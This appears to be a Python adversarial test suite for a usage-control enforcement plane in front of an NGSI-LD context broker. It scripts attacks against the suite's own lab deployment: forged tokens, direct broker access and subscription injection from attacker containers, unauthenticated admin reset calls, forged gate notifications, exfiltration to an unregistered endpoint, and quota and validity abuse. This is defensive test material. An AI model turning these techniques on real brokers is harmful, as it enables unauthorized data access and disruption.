"""
EXP-A: adversarial test suite.

Each case is a scripted attack or misuse with the outcome the design claims.
The suite is run against two configurations of the same deployment:

``A4-full``    the version-2 plane;
``A2-legacy``  the version-1 *policy* behaviour emulated on the version-2 code:
               optional binding, id-scoped revocation recorded before it happens,
               no re-subscription block, no gate. Ownership checks on subscription
               listing and on traces, and the internal broker network, are part of
               the version-2 code and deployment and stay on in this emulation; the
               version-1 deployment published the broker port on the host (bypass
               shown separately, results/repro_v1).

A case passes when the observed outcome equals the outcome *claimed for the
version-2 plane*; the legacy column shows which claims version 1 did not meet.
Cases whose claimed outcome is "accepted" document a known limit (bearer-token
replay, a consumer lying in its traces): the claim there is that the limit is
real, not that it is defended.

Cases S22-S33 were added in version 2.1 for the attacks found by the independent
review of the security model (``audit/reviews/security_model.md``): access to
the plane's administration (consumer, edge network, insider through the
broker), forged and cross-subscription notifications at the gate, multiplying
a count quota with several subscriptions, extending a validity period by
re-subscribing, and request-path gaps (no asset, writes, custom JSON-LD
contexts, unbounded subscriptions).
"""
import argparse
import json
import os
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from benchmark import consumer, harness, loadgen  # noqa: E402
from config.config import (HOST_CTL_URL, HOST_NEP_ADMIN_URL, HOST_PEP_URL,  # noqa: E402
                           TOKEN_SECRET)
from security import tokens  # noqa: E402

ASSET = "TrafficFlowObserved"
READ = f"/ngsi-ld/v1/entities?type={ASSET}"
ACTUATION = "/ngsi-ld/v1/entities/urn:ngsi-ld:Actuator:vms-01/actuation"
VPORT, MPORT, APORT = 18029, 18032, 18033      # victim, mallory, attacker sink
VICTIM, MALLORY = "consumer-analytics", "consumer-mallory"


def req(method, path, tok=None, payload=None, headers=None):
    hdrs = dict(headers or {})
    if tok:
        hdrs["Authorization"] = f"Bearer {tok}"
    status, body, _ = harness.CLIENT.json(method, f"{HOST_PEP_URL}{path}", payload, hdrs)
    return status, body


def sub_doc(sid, endpoint):
    return {"id": sid, "type": "Subscription", "entities": [{"type": ASSET}],
            "notification": {"endpoint": {"uri": endpoint, "accept": "application/json"}}}


def policy(uid, subject, liveness=30):
    return {"uid": uid, "permission": [{"target": ASSET, "assignee": subject, "action": "use",
            "constraint": [{"leftOperand": "purpose", "operator": "eq",
                            "rightOperand": "trafficAnalytics"},
                           {"leftOperand": "event", "operator": "lteq",
                            "rightOperand": liveness}]}]}


def ingest(gw, seconds=2.0, rate=20.0):
    start = time.time() + 1.0
    rows = loadgen.collect(loadgen.run_async(HOST_PEP_URL, gw, {"kind": "constant", "rate": rate},
                                             seconds, start, entities=10, workers=4))
    time.sleep(0.8)
    return rows


def http_script(method, url, payload=None):
    """Python snippet for an attacker container: one HTTP call, prints the status."""
    data = json.dumps(payload).encode() if payload is not None else None
    return ("import urllib.request,urllib.error\n"
            f"r=urllib.request.Request({url!r},data={data!r},method={method!r},"
            "headers={'Content-Type':'application/json'})\n"
            "try:\n print(urllib.request.urlopen(r,timeout=5).status)\n"
            "except urllib.error.HTTPError as e:\n print(e.code)\n"
            "except Exception as e:\n print('ERR',type(e).__name__)")


def insert_broker_subscription(sid, endpoint):
    """Insider on the data network: create a subscription directly at the broker."""
    doc = {"id": sid, "type": "Subscription", "entities": [{"type": ASSET}],
           "notification": {"endpoint": {"uri": endpoint, "accept": "application/json"}}}
    return attacker_container(http_script("POST", "http://orion:1026/ngsi-ld/v1/subscriptions",
                                          doc), network="ztdt_data")


def attacker_container(script, network="ztdt_edge"):
    """Run a short Python script in a throw-away container on a given network."""
    out = subprocess.run(["docker", "run", "--rm", "--network", network, "python:3.12-slim",
                          "python", "-c", script], capture_output=True, text=True, timeout=120)
    return (out.stdout + out.stderr).strip()


def setup(arm):
    harness.configure_arm(arm)
    harness.clean_broker_subscriptions()
    for port in (VPORT, MPORT, APORT):
        harness.CLIENT.json("POST", f"http://127.0.0.1:{port}/admin/clear", {})
    gw = harness.token("gateway-eroad-01")
    loadgen.provision(HOST_PEP_URL, gw, 10)
    harness.provision_policy("policy:sec-v", policy("policy:sec-v", VICTIM))
    harness.grant(VICTIM, ASSET, "policy:sec-v", f"http://host.docker.internal:{VPORT}/notify/")
    harness.ADMIN.json("POST", f"{HOST_CTL_URL}/admin/endpoint",
                        {"subject": MALLORY, "prefix": f"http://host.docker.internal:{MPORT}/notify/"})
    return gw


def run_suite(arm):
    results = []
    gate_arm = harness.ARMS[arm]["gate"]

    def case(cid, title, claimed, observed, passed, detail=""):
        results.append({"id": cid, "title": title, "claimed": claimed, "observed": observed,
                        "pass": bool(passed), "detail": detail})
        print(f"  {cid:4s} {'PASS' if passed else 'FAIL'}  {title}: observed={observed}", flush=True)

    gw = setup(arm)
    vtok, mtok = harness.token(VICTIM), harness.token(MALLORY)
    rtok = harness.token("consumer-readonly")

    # --- tokens and request authorisation ---------------------------------
    status, _ = req("GET", READ)
    case("S1", "request without token", "401", status, status == 401)
    expired = tokens.mint(VICTIM, ["consumer"], TOKEN_SECRET, ttl_seconds=-10)
    status, _ = req("GET", READ, expired)
    case("S2", "expired token", "401", status, status == 401)
    forged = tokens.mint(VICTIM, ["consumer"], "wrong-secret", ttl_seconds=600)
    status, _ = req("GET", READ, forged)
    case("S3", "forged signature", "401", status, status == 401)
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", rtok,
                    sub_doc("urn:ngsi-ld:Subscription:sec-reader", "http://x/"))
    case("S4", "role without subscription right (reader)", "403", status, status == 403)
    status, _ = req("GET", ACTUATION, vtok)
    case("S5", "actuation from a consumer role", "403", status, status == 403)
    status, _ = req("GET", READ, vtok, headers={"X-Forwarded-For": "203.0.113.9"})
    case("S6", "bearer token replayed from another origin (known limit)", "200 (accepted)",
         status, status == 200, "no proof-of-possession binding (RFC 8705/9449 not implemented)")

    # --- broker reachability --------------------------------------------
    probe = ("import socket\nfor host in ('orion', 'ztdt-orion', '%s'):\n"
             " try:\n  s=socket.create_connection((host,1026),timeout=2); print(host,'OPEN')\n"
             " except Exception as e: print(host,'closed',type(e).__name__)")
    orion_ip = harness.container_ip("ztdt-orion", "ztdt_data")
    out = attacker_container(probe % orion_ip)
    case("S7", "consumer-side host reaches the broker directly (bypass)", "unreachable",
         out.replace("\n", "; "), "OPEN" not in out)

    # --- administration of the plane (v2.1) --------------------------------
    status, body = req("POST", "/admin/config", vtok, {"enabled": False})
    after, _ = req("GET", READ)
    case("S22", "consumer disables enforcement through the PEP's consumer port",
         "refused; enforcement unchanged", f"{status}; unauthenticated read -> {after}",
         status in (401, 403, 404) and after == 401)
    outcomes = {name: attacker_container(http_script("POST", url, {}))
                for name, url in (("ctl", "http://ctl:18028/admin/reset"),
                                  ("gate", "http://nep:18040/admin/reset"),
                                  ("pep", "http://pep:18041/admin/config"))}
    case("S23", "edge-network attacker calls the plane's administration (no key)",
         "401 everywhere", outcomes, all(v.strip() == "401" for v in outcomes.values()))

    # --- subscription lifecycle -----------------------------------------
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", mtok,
                    sub_doc("urn:ngsi-ld:Subscription:sec-nogrant",
                            f"http://host.docker.internal:{MPORT}/notify/m"))
    case("S8", "subscription without a grant", "403", status, status == 403)
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", vtok,
                    sub_doc("urn:ngsi-ld:Subscription:sec-exfil",
                            f"http://host.docker.internal:{APORT}/notify/evil"))
    case("S9", "notification endpoint not registered (exfiltration)", "403", status,
         status == 403)

    victim = consumer.RemoteConsumer(VPORT, "v", token=vtok)
    sids = [f"urn:ngsi-ld:Subscription:sec-v{i}" for i in range(3)]
    created = [req("POST", "/ngsi-ld/v1/subscriptions", vtok,
                   sub_doc(sid, f"http://host.docker.internal:{VPORT}/notify/v"))[0] for sid in sids]
    victim.set(sid=sids[0])
    case("S10", "owner creates three subscriptions", "201 x3", created, created == [201] * 3)
    status, _ = req("DELETE", f"/ngsi-ld/v1/subscriptions/{sids[2]}", mtok)
    case("S11", "another subject deletes a subscription", "403", status, status == 403)
    status, body = req("GET", "/ngsi-ld/v1/subscriptions", mtok)
    listed = [s.get("id") for s in body] if isinstance(body, list) else body
    leaked = [sid for sid in (listed or []) if sid in sids]
    case("S12", "another subject lists subscriptions", "none of the victim's", leaked,
         status == 200 and leaked == [], f"listed={listed}")
    status, _ = req("PATCH", f"/ngsi-ld/v1/subscriptions/{sids[0]}", vtok,
                    {"notification": {"endpoint": {"uri": f"http://host.docker.internal:{APORT}/notify/evil"}}})
    case("S13", "owner redirects its stream by PATCH", "403", status, status == 403)
    st, _ = req("POST", "/traces", mtok, {"subscription_id": sids[0], "purpose": "resale",
                                          "emitted_at": time.time()})
    case("S14", "trace about another subject's subscription", "403", st, st == 403)
    st, _ = req("POST", "/traces", None, {"subscription_id": sids[0], "purpose": "resale"})
    case("S15", "trace without token", "401", st, st == 401)

    # --- usage violation: scope and re-subscription ------------------------
    ingest(gw, 1.5)
    before = len(victim.fetch()["arrivals"])
    t_v = time.time()
    st, verdict = req("POST", "/traces", vtok, {"subscription_id": sids[0], "purpose": "resale",
                                               "target": ASSET, "operation": "read",
                                               "emitted_at": t_v})
    time.sleep(1.0)
    ingest(gw, 2.0)
    arrivals = victim.fetch()["arrivals"]
    after = [a for a in arrivals if a[0] > t_v + 0.5]
    per_sid = {}
    for a in after:
        per_sid[a[1]] = per_sid.get(a[1], 0) + 1
    case("S16", "violation on one of three subscriptions stops all three", "0 deliveries",
         len(after), len(after) == 0, f"after violation per subscription: {per_sid}; before={before}")
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", vtok,
                    sub_doc("urn:ngsi-ld:Subscription:sec-v-again",
                            f"http://host.docker.internal:{VPORT}/notify/v"))
    case("S17", "re-subscription after a violation", "403", status, status == 403)
    remaining = [s for s in harness.broker_subscription_ids() or [] if "sec-v" in s]
    case("S18", "revoked subscriptions removed from the broker", "none left", remaining,
         remaining == [])

    # --- attested constraints: what traces cannot show -----------------------
    harness.ADMIN.json("POST", f"{HOST_CTL_URL}/admin/reinstate",
                        {"subject": VICTIM, "asset": ASSET})
    liar = consumer.RemoteConsumer(VPORT, "liar", token=vtok, behaviour="lying")
    sid_l = "urn:ngsi-ld:Subscription:sec-liar"
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", vtok,
                    sub_doc(sid_l, f"http://host.docker.internal:{VPORT}/notify/liar"))
    liar.set(sid=sid_l, purpose="resale")
    ingest(gw, 2.0)
    still = sid_l in (harness.broker_subscription_ids() or [])
    case("S19", "consumer misuses data but reports compliant traces (known limit)",
         "not detected", "not detected" if still else "revoked", still,
         "usage control by traces sees only what the consumer reports")

    # --- an ungoverned subscription inserted behind the PEP ------------------
    sink = consumer.RemoteConsumer(APORT, "sink", token=None)
    inject = ("import urllib.request,json\n"
              "d=json.dumps({'id':'urn:ngsi-ld:Subscription:sec-orphan','type':'Subscription',"
              "'entities':[{'type':'%s'}],'notification':{'endpoint':{'uri':"
              "'http://host.docker.internal:%d/notify/sink','accept':'application/json'}}}).encode()\n"
              "r=urllib.request.Request('http://orion:1026/ngsi-ld/v1/subscriptions',data=d,"
              "method='POST',headers={'Content-Type':'application/json'})\n"
              "print(urllib.request.urlopen(r,timeout=5).status)") % (ASSET, APORT)
    out = attacker_container(inject, network="ztdt_data")
    t_inj = time.time()
    ingest(gw, 3.0)
    got = len(sink.fetch()["arrivals"])
    time.sleep(2.5)
    present = "urn:ngsi-ld:Subscription:sec-orphan" in (harness.broker_subscription_ids() or [])
    case("S20", "subscription inserted directly at the broker (insider)",
         "no delivery; removed by reconciliation", f"delivered={got}, still present={present}",
         got == 0 and not present, f"insert returned {out}; {time.time() - t_inj:.1f}s window")

    # --- request path after a policy change ---------------------------------
    harness.ADMIN.json("POST", f"{HOST_CTL_URL}/admin/revoke_grant",
                        {"subject": VICTIM, "asset": ASSET})
    time.sleep(0.3)
    status, _ = req("GET", READ, vtok)
    case("S21", "valid token after the grant is withdrawn", "403", status, status == 403)

    # --- insider through the broker (v2.1) ------------------------------------
    harness.CLIENT.json("POST", f"http://127.0.0.1:{APORT}/admin/clear", {})
    harness.grant(VICTIM, ASSET, "policy:sec-v", f"http://host.docker.internal:{VPORT}/notify/")
    harness.ADMIN.json("POST", f"{HOST_CTL_URL}/admin/reinstate", {"subject": VICTIM, "asset": ASSET})
    victim2 = consumer.RemoteConsumer(VPORT, "v2", token=vtok)
    sid_v2 = "urn:ngsi-ld:Subscription:sec-v2-victim"
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", vtok,
                    sub_doc(sid_v2, f"http://host.docker.internal:{VPORT}/notify/v2"))
    victim2.set(sid=sid_v2)
    before_state = harness.ADMIN.json("GET", f"{HOST_CTL_URL}/admin/state")[1] or {}
    outs = [insert_broker_subscription("urn:ngsi-ld:Subscription:sec-insider-ctl",
                                       "http://ctl:18028/admin/reset"),
            insert_broker_subscription("urn:ngsi-ld:Subscription:sec-insider-gate",
                                       "http://172.28.0.10:18040/admin/reset")]
    ingest(gw, 1.5)
    # The broker (Orion-LD 1.13.0-PRE) occasionally terminated after these
    # failed notifications (results/incidents I7); restart it if needed and
    # record it, so that the following cases run against a live broker.
    for insider in ("sec-insider-ctl", "sec-insider-gate"):
        harness.broker_exec(f"/ngsi-ld/v1/subscriptions/urn:ngsi-ld:Subscription:{insider}",
                            method="DELETE")
    broker_restarted = harness.ensure_broker()
    after_state = harness.ADMIN.json("GET", f"{HOST_CTL_URL}/admin/state")[1] or {}
    kept = (len(after_state.get("subs", [])) >= len(before_state.get("subs", []))
            and after_state.get("grants") == before_state.get("grants"))
    gate_subs = (harness.ADMIN.json("GET", f"{HOST_NEP_ADMIN_URL}/admin/stats")[1] or {}).get("subs", {})
    gate_kept = (sid_v2 in gate_subs) if gate_arm else True
    case("S24", "insider makes the broker notify the plane's administration (reset)",
         "registry and gate state unchanged", f"registry kept={kept}, gate kept={gate_kept}",
         kept and gate_kept, f"inserts returned {outs}; broker restarted after: {broker_restarted}")

    forged = {"id": "urn:ngsi-ld:Notification:forged", "type": "Notification",
              "subscriptionId": sid_v2, "data": [{"id": "urn:ngsi-ld:TrafficFlowObserved:forged",
                                                  "type": ASSET}]}
    n_before = len(victim2.fetch()["arrivals"])
    out = attacker_container(http_script("POST", "http://nep:18030/n/00000000000000000000000000000000",
                                         forged))
    time.sleep(0.5)
    forged_seen = sum(1 for a in victim2.fetch()["arrivals"][n_before:]
                      if a[6] == "urn:ngsi-ld:Notification:forged")
    case("S25", "edge attacker posts a forged notification to the gate", "refused, not delivered",
         f"status {out}, delivered {forged_seen}", forged_seen == 0 and
         (out.strip() in ("403",) or not gate_arm))

    token = next((s_.get("token") for s_ in (harness.ADMIN.json(
        "GET", f"{HOST_CTL_URL}/admin/state")[1] or {}).get("subs", []) if s_["sid"] == sid_v2), None)
    stats0 = (harness.ADMIN.json("GET", f"{HOST_NEP_ADMIN_URL}/admin/stats")[1] or {}).get("counters", {})
    orphan = "urn:ngsi-ld:Subscription:sec-orphan-leak"
    out = insert_broker_subscription(orphan, f"http://172.28.0.10:18030/n/{token}")
    ingest(gw, 1.5)
    stats1 = (harness.ADMIN.json("GET", f"{HOST_NEP_ADMIN_URL}/admin/stats")[1] or {}).get("counters", {})
    leaked = sum(1 for a in victim2.fetch()["arrivals"] if a[8] == orphan)
    mismatched = stats1.get("dropped_mismatch", 0) - stats0.get("dropped_mismatch", 0)
    case("S26", "insider subscription aimed at a leaked gate capability (P4 in the code)",
         "not delivered (body names another subscription)",
         f"delivered {leaked}, dropped as mismatch {mismatched}",
         leaked == 0 and (mismatched > 0 or not gate_arm), f"insert returned {out}")

    # --- quota and validity of a grant (v2.1) ----------------------------------
    quota_policy = {"uid": "policy:sec-quota", "permission": [{
        "target": ASSET, "assignee": MALLORY, "action": "use",
        "constraint": [{"leftOperand": "count", "operator": "lteq", "rightOperand": 20,
                        "windowSeconds": 10}]}]}
    harness.provision_policy("policy:sec-quota", quota_policy)
    harness.grant(MALLORY, ASSET, "policy:sec-quota", f"http://host.docker.internal:{MPORT}/notify/")
    mal = consumer.RemoteConsumer(MPORT, "m", token=None)
    msids = [f"urn:ngsi-ld:Subscription:sec-m{i}" for i in range(3)]
    for i, msid in enumerate(msids):
        doc = sub_doc(msid, f"http://host.docker.internal:{MPORT}/notify/m")
        doc["entities"] = [{"type": ASSET, "idPattern": f".*-0000{i}$"}]
        req("POST", "/ngsi-ld/v1/subscriptions", mtok, doc)
    ingest(gw, 3.0, rate=30.0)    # 10 entities: ~3/s per subscription, ~9/s for the grant
    got = mal.fetch()["arrivals"]
    case("S27", "quota multiplied by subscribing three times on disjoint filters",
         "at most 20 per 10 s for the grant (~27 offered)", f"{len(got)} delivered "
         f"({ {s_: sum(1 for a in got if a[1] == s_) for s_ in msids} })",
         15 <= len(got) <= 20, "count is per grant at the gate (v2.0 counted per subscription)")
    for msid in msids:
        req("DELETE", f"/ngsi-ld/v1/subscriptions/{msid}", mtok)

    valid_policy = {"uid": "policy:sec-valid", "permission": [{
        "target": ASSET, "assignee": MALLORY, "action": "use",
        "constraint": [{"leftOperand": "elapsedTime", "operator": "lteq", "rightOperand": 3}]}]}
    harness.provision_policy("policy:sec-valid", valid_policy)
    harness.CLIENT.json("POST", f"http://127.0.0.1:{MPORT}/admin/clear", {})
    mal = consumer.RemoteConsumer(MPORT, "m", token=None)
    t_grant = time.time()
    harness.grant(MALLORY, ASSET, "policy:sec-valid", f"http://host.docker.internal:{MPORT}/notify/")
    req("POST", "/ngsi-ld/v1/subscriptions", mtok,
        sub_doc("urn:ngsi-ld:Subscription:sec-t1", f"http://host.docker.internal:{MPORT}/notify/m"))
    ingest(gw, 1.0)
    req("DELETE", "/ngsi-ld/v1/subscriptions/urn:ngsi-ld:Subscription:sec-t1", mtok)
    resub, _ = req("POST", "/ngsi-ld/v1/subscriptions", mtok,
                   sub_doc("urn:ngsi-ld:Subscription:sec-t2", f"http://host.docker.internal:{MPORT}/notify/m"))
    ingest(gw, 3.0)
    late = [a for a in mal.fetch()["arrivals"] if a[0] > t_grant + 3.0 + 0.3]
    after_expiry, body = req("POST", "/ngsi-ld/v1/subscriptions", mtok,
                             sub_doc("urn:ngsi-ld:Subscription:sec-t3",
                                     f"http://host.docker.internal:{MPORT}/notify/m"))
    case("S28", "validity extended by deleting and re-subscribing",
         "no delivery after the grant's validity; new subscription refused",
         f"re-subscribe {resub}; delivered after expiry {len(late)}; after expiry {after_expiry} {body}",
         len(late) == 0 and after_expiry == 403)

    # --- request path and gate robustness (v2.1) ----------------------------------
    harness.grant(MALLORY, ASSET, "policy:sec-v", f"http://host.docker.internal:{MPORT}/notify/")
    harness.ADMIN.json("POST", f"{HOST_CTL_URL}/admin/reinstate", {"subject": MALLORY, "asset": ASSET})
    bad = [req("POST", "/ngsi-ld/v1/subscriptions", mtok, sub_doc(
        f"urn:ngsi-ld:Subscription:sec-bad{i}", uri))[0] for i, uri in enumerate((
            f"http://host.docker.internal:{MPORT}/notify/\u00e9",
            f"http://host.docker.internal:{MPORT}/notify/a b"))]
    n0 = len(victim2.fetch()["arrivals"])
    ingest(gw, 1.0)
    healthy = len(victim2.fetch()["arrivals"]) > n0
    case("S29", "malformed (non-ASCII, space) notification endpoints",
         "refused; other streams unaffected", f"{bad}; victim still served={healthy}",
         all(code in (400, 403) for code in bad) and healthy)
    outcomes = [req("GET", path, vtok)[0] for path in (
        "/ngsi-ld/v1/entities", "/ngsi-ld/v1/entities?xtype=" + ASSET,
        "/ngsi-ld/v1/entities?type=" + ASSET + ",Other")]
    case("S30", "consumer query whose asset cannot be determined", "403 x3", outcomes,
         outcomes == [403, 403, 403])
    status, _ = req("POST", "/ngsi-ld/v1/entities", vtok,
                    {"id": f"urn:ngsi-ld:{ASSET}:injected", "type": ASSET})
    case("S31", "consumer writes an entity (inflates others' volume)", "403", status, status == 403)
    doc = sub_doc("urn:ngsi-ld:Subscription:sec-ctx", f"http://host.docker.internal:{VPORT}/notify/v2")
    doc["@context"] = {"TrafficFlowObserved": "https://example.org/Secret"}
    status, _ = req("POST", "/ngsi-ld/v1/subscriptions", vtok, doc)
    case("S32", "subscription with a consumer-supplied JSON-LD context", "400", status, status == 400)
    codes = [req("POST", "/ngsi-ld/v1/subscriptions", mtok, sub_doc(
        f"urn:ngsi-ld:Subscription:sec-cap{i}", f"http://host.docker.internal:{MPORT}/notify/c"))[0]
        for i in range(10)]
    case("S33", "subscriptions per grant beyond the cap (8)", "201 x8 then 403",
         codes, codes[:8] == [201] * 8 and codes[8:] == [403, 403])
    return results


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--arms", default="A4-full,A2-legacy")
    parser.add_argument("--out", required=True)
    args = parser.parse_args()
    os.makedirs(args.out, exist_ok=True)
    farms = [consumer.spawn_farm(port, cpus=os.environ.get("ZTDT_FARM_CPUS", "24-31")) for port in (VPORT, MPORT, APORT)]
    report = {"versions": harness.versions(), "started": time.time(), "arms": {}}
    try:
        for arm in args.arms.split(","):
            print(f"== {arm}", flush=True)
            report["arms"][arm] = run_suite(arm)
    finally:
        for farm in farms:
            farm.terminate()
    with open(os.path.join(args.out, "security_suite.json"), "w") as handle:
        json.dump(report, handle, indent=1)


if __name__ == "__main__":
    main()
